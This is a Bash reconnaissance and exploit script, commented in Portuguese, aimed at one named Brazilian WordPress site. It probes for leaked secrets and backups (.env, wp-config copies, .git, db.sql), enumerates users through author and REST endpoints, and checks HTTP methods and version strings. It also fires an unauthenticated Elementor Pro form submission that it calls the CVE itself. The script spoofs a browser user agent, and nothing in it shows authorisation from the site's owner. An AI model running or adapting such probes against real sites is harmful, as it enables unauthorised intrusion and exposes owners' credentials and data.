#!/usr/bin/env bash
# probe-crit - varredura rapida de vulnerabilidades classicas do site (critical hunt)
set -u
BASE="https://rotaverdegoias.com.br"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvgc"; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/crit.log"; }
g(){ # $1=label $2=path
  local label="$1" path="$2" code len
  code=$(curl -s -o "$OUT/b.txt" -w '%{http_code}' --max-time 20 --connect-timeout 8 -A "$UA" "$BASE$path")
  len=$(wc -c < "$OUT/b.txt")
  log "P[$label] $path => $code len=$len :: $(head -c 150 "$OUT/b.txt" | tr '\n' ' ')"
}

log "=== PROBE-CRIT START ==="
log "--- 1. Exposicoes de arquivo ---"
g env           "/.env"
g wpcfg-bak     "/wp-config.php.bak"
g wpcfg-old     "/wp-config.php.old"
g wpcfg-swap    "/.wp-config.php.swp"
g git-head      "/.git/HEAD"
g debug         "/wp-content/debug.log"
g readme        "/readme.html"
g license       "/license.txt"
g htaccess      "/.htaccess"
g backup-zip    "/backup.zip"
g db-sql        "/db.sql"
g composer      "/composer.json"
log "--- 2. Superficies de entrada ---"
g xmlrpc        "/xmlrpc.php"
g xmlrpc-rsd    "/xmlrpc.php?rsd"
g wp-login      "/wp-login.php"
g register      "/wp-login.php?action=register"
g author-enum   "/?author=1"
g rest-users    "/wp-json/wp/v2/users"
g rest-route-users "/?rest_route=/wp/v2/users"
g feed          "/feed/"
g wp-cron       "/wp-cron.php"
log "--- 3. Headers de seguranca (home) ---"
curl -s -D "$OUT/h.txt" -o /dev/null --max-time 20 -A "$UA" "$BASE/"
grep -iE '^(strict-transport|content-security|x-frame|x-content-type|referrer-policy|permissions-policy|server|x-powered-by|via|set-cookie):' "$OUT/h.txt" | sed 's/^/  h: /' | tee -a "$OUT/crit.log"
log "--- 4. Metodos ---"
code=$(curl -s -o "$OUT/b.txt" -w '%{http_code}' --max-time 15 -A "$UA" -X TRACE "$BASE/")
log "P[trace] TRACE / => $code :: $(head -c 100 "$OUT/b.txt" | tr '\n' ' ')"
code=$(curl -s -o "$OUT/b.txt" -w '%{http_code}' --max-time 15 -A "$UA" -X OPTIONS -D "$OUT/h2.txt" "$BASE/wp-json/")
log "P[options] OPTIONS /wp-json/ => $code :: $(grep -i '^allow:' "$OUT/h2.txt" | head -1 | tr -d '\r')"
log "--- 5. Upload sem nonce (o CVE em si) ---"
code=$(curl -s -o "$OUT/b.txt" -w '%{http_code}' --max-time 60 -A "$UA" -X POST "$BASE/wp-admin/admin-ajax.php" \
  -F action=elementor_pro_forms_send_form -F post_id=47 -F form_id=29ea748 -F queried_id=47 \
  -F "form_fields[name]=Probe" -F "form_fields[email]=probe@example.com.br" \
  -F "form_fields[message]=crit probe" -F "form_fields[assunto_ouvidoria]=Elogio" \
  -F "form_fields[tipo_pessoa]=Pessoa fisica" -F "form_fields[field_1c798fe]=1" \
  -F "form_fields[field_9860879]=1" -F "form_fields[field_15bd7d3]=62-99999-9999")
log "P[upload-noncede] POST sem nonce => $code :: $(head -c 140 "$OUT/b.txt" | tr '\n' ' ')"
log "--- 6. Version disclosure ---"
curl -s --max-time 20 -A "$UA" "$BASE/" -o "$OUT/home.html"
grep -oiE '<meta name="generator"[^>]*>' "$OUT/home.html" | head -6 | sed 's/^/  gen: /' | tee -a "$OUT/crit.log"
grep -oE 'ver=[0-9.]+' "$OUT/home.html" | sort -u | head -10 | sed 's/^/  ver: /' | tee -a "$OUT/crit.log"
log "=== PROBE-CRIT END ==="